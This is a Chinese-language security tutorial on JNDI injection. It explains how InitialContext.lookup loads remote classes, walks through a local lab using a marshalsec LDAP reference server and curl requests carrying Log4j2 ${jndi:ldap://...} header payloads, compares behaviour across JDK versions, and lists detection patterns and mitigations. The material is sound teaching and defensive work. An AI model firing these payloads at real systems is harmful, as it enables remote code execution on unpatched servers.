JNDI 注入
========================================

本节导学
----------------------------------------
学完这一节，你能说清 ``InitialContext.lookup`` 到底做了什么，能在本地搭一个引用服务让客户端加载你写的类，并能判断某个 JDK 版本下这条路是否还通。
前置知识：Java 类加载与反射、RMI 与 LDAP 的基本概念（见 ``language/java/rmi`` 与网络章的目录服务部分）。
工作中它出现在：审计任何把外部字符串传给 ``lookup`` 的代码；排查日志组件、报表组件、中间件里的表达式求值入口。

原理
----------------------------------------
JNDI 是 Java 的"名字到对象"查询接口。类比电话簿：你报一个名字，它返回对应对象；名字里若带协议前缀（``ldap://``、``rmi://``），等于告诉它"去这本外部电话簿里查"。
查回来的东西有三种：一个实现好的对象、一个引用（Reference，里面写着"去哪个地址加载哪个类"）、一段序列化数据。危险在第二种——客户端照着引用去远程取类，取回来就会加载并初始化。
因果链：外部输入进入 ``lookup`` → 名字里带攻击者可控的协议与地址 → 客户端连上攻击者的目录服务 → 服务返回指向远程类的 Reference → 客户端加载并实例化该类的工厂 → 类静态块或构造函数里的代码被执行。

JNDI 的组成
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
- Naming Service：键值式映射，名字到对象，典型实现是 RMI Registry
- Directory Service：树状结构，能挂属性，典型实现是 LDAP
- Context：``InitialContext`` 是入口，``lookup``、``bind``、``rebind`` 都在它上面
- Reference：一份远程类说明书，三要素为类名、工厂类名、工厂地址

分类与判断
----------------------------------------
按协议分，判据是名字前缀。
- ``rmi://``：走 RMI Registry，返回 Reference 时是否加载远程工厂受 ``com.sun.jndi.rmi.object.trustURLCodebase`` 控制
- ``ldap://``：属性里可直接放 ``javaClassName``、``javaCodeBase``、``javaFactory``，历史限制最宽松
- ``corba`` 与 ``iiop``：受 ``com.sun.jndi.cosnaming.object.trustURLCodebase`` 控制，现实中少见
- ``dns://``：只能做解析，用来证明"名字被带出去了"，不能执行代码

按返回体分，判据是服务端给了什么。
- 远程类加载：返回 Reference 且客户端允许远程加载，最直接的一条
- 本地 gadget：高版本禁掉远程加载后，改为返回序列化对象配合目标 classpath 里的类
- 仅探测：DNS 或 HTTP 回连，只确认注入点存在，不追求执行

前置知识速查
----------------------------------------
- ``lookup`` 的调用形式：``new InitialContext().lookup(name)``，name 可带协议、主机与端口
- Reference 三要素缺一不可：类名、工厂类、工厂地址
- LDAP 属性名对应关系：``javaClassName`` 是类名，``javaCodeBase`` 是 HTTP 地址，``javaFactory`` 是工厂类全名
- 类加载顺序：先找本地 classpath，找不到才去 codebase，所以类名不能与本地已有类重名
- 日志侧入口：Log4j2 的 ``${jndi:...}`` 属于 Lookup 机制，日志内容一旦被解析就会触发

环境准备
----------------------------------------
- 客户端：JDK 8u102 一类版本，用来看"允许远程加载"的表现；再备 8u191 与 17 做对照
- 服务端：本地起 LDAP 或 RMI 引用服务，可用公开的 marshalsec，也可用 UnboundID 写几十行
- HTTP：把编译好的 ``Exploit.class`` 放进本地 HTTP 根目录，端口统一用 PORT 占位
- 靶场：vulhub 的 log4j2 或 fastjson 环境，地址统一写 TARGET:PORT

第一步：先看 lookup 把请求发向哪里
----------------------------------------
::

    # 客户端先填一个不存在的地址，看它报什么错
    new InitialContext().lookup("ldap://TARGET_IP:1389/a");

    # 同时在服务端抓包，只关心这两个端口
    tcpdump -i any -n port 389 or port 1389

应看到：客户端抛连接异常或超时，抓包显示它主动去连了目标端口。这一步证明"名字里的地址会被客户端执行"，注入才有意义。

第二步：搭引用服务，让客户端加载你的类
----------------------------------------
::

    # 1) 准备一个带静态块的类，本地实验只做无副作用的打印
    public class Exploit {
        static { System.out.println("[loaded] Exploit"); }
    }

    # 2) 编译后放进 HTTP 根目录
    javac Exploit.java -d WEB_ROOT

    # 3) 起引用服务，指向 HTTP 上的类
    java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://TARGET_IP:HTTP_PORT/#Exploit" PORT

    # 4) 客户端 lookup
    new InitialContext().lookup("ldap://TARGET_IP:PORT/Exploit");

应看到：客户端控制台出现 ``[loaded] Exploit``，同时 HTTP 日志里有对 ``Exploit.class`` 的 GET。两个信号同时出现，才说明远程类加载这条路是通的。
若只有 GET 没有 ``[loaded]``，说明类被下载但没有初始化成功，先查类名与包名是否一致。

第三步：对照 JDK 的版本闸门
----------------------------------------
- 6u141、7u131、8u121 起：``com.sun.jndi.ldap.object.trustURLCodebase`` 默认 false，LDAP 远程工厂类不再加载
- 6u211、7u201、8u191 起：进一步限制本地工厂类，早期绕过手法基本失效
- JDK 11 与 17：默认配置下只剩"返回本地可用 gadget"这一条路

应看到：同一份 lookup 代码在 8u102 上加载成功，在 8u191 上只连目录服务、不再取 class。
判读方式：看客户端有没有发出 ``.class`` 请求，而不是看有没有报错。

第四步：把注入点接到日志上
----------------------------------------
Log4j2 渲染日志时会解析 ``${...}``，其中 jndi 是一种 Lookup。

::

    # 本地 demo：把请求头直接交给 logger
    logger.info("ua={}", request.getHeader("User-Agent"));

    # 先只用 DNS 验证表达式是否被解析
    curl -H 'User-Agent: ${jndi:dns://TARGET_IP/a}' http://TARGET:PORT/

    # 再换成 LDAP，走完整链路
    curl -H 'User-Agent: ${jndi:ldap://TARGET_IP:PORT/Exploit}' http://TARGET:PORT/

应看到三段递进信号：DNS 服务端出现查询记录（表达式被执行）、目录服务出现连接、HTTP 服务收到 class 请求。缺哪一段，问题就卡在对应那一层。

第五步：检测与缓解
----------------------------------------
- 流量：报文里出现 ``${jndi:``、``${lower:``、``${env:``、``${sys:`` 一类表达式
- 外连：应用进程主动连陌生 389、636、1099 端口，且时间点与日志写入吻合
- 回溯：历史访问日志里搜 ``jndi:``，重点看 UA、XFF、URL 路径、登录失败的用户名
- 缓解一：升级到修复版本，这是唯一彻底的做法
- 缓解二：临时移除 ``JndiLookup`` 类，或设置 ``log4j2.formatMsgNoLookups=true``\ （2.10 及以上有效）
- 缓解三：收敛出网，只放行必要目标，禁止内网任意端口互访

验证与判读
----------------------------------------
- 成功证据分三级：DNS 查询记录、目录服务连接、class 被取回并打印，越往后越硬
- 只有 DNS 记录：说明表达式被解析，但 JNDI 没走到远程加载，多半是协议或版本问题
- 有目录连接无 class 请求：客户端已禁用远程 codebase，改走本地 gadget
- class 被取回却不执行：类名与 ``javaClassName`` 不一致，或工厂构造抛了异常
- 失败时先查三件事：输入是否真的进入日志、目标能否出网、JDK 小版本

常见坑
----------------------------------------
- 现象：lookup 毫无反应。原因：表达式没被解析，日志组件已关闭 Lookup 或输入没进日志。
- 现象：服务端收到连接但拿不到类。原因：JDK 版本已禁用远程 codebase，属预期。
- 现象：类下载了却没执行。原因：类名、包名与引用里声明的不一致。
- 现象：第一次失败后一直失败。原因：JNDI 缓存了失败结果，换个名字再试。
- 现象：内网可达、外网不通。原因：目标限制出网，需要把服务放在可达网段，或改用本地 gadget。

练习
----------------------------------------
1. 用 DNS 协议验证一个 lookup 注入点，并说明为什么它不能证明命令执行
2. 在 8u102 与 8u191 上各跑一次第二步，记录两边的差异并解释
3. 给 Reference 补上工厂地址，让类从另一个 HTTP 目录加载
4. 在本地 log4j2 demo 里用三种不同请求头触发同一个表达式，比较结果差异
5. 组合题：目标 JDK 已升级且禁止出网，设计一条只用本地类的验证方案，并写清前置条件

小结
----------------------------------------
原理：``lookup`` 接受带协议的名字，并会照引用去远程加载类。
判据：名字可控、协议可达、JDK 未禁用远程加载，三条齐了才成立。
动作：先 DNS 探路，再起引用服务取 class，最后按版本决定是远程加载还是本地 gadget。

参考链接
----------------------------------------
- `A Journey From JNDI LDAP Manipulation To RCE (BlackHat 2016) <https://www.blackhat.com/docs/us-16/materials/us-16-Munoz-A-Journey-From-JNDI-LDAP-Manipulation-To-RCE.pdf>`_
- `Oracle JNDI Tutorial <https://docs.oracle.com/javase/tutorial/jndi/>`_
- `Apache Log4j Security <https://logging.apache.org/log4j/2.x/security.html>`_
- `marshalsec <https://github.com/mbechler/marshalsec>`_
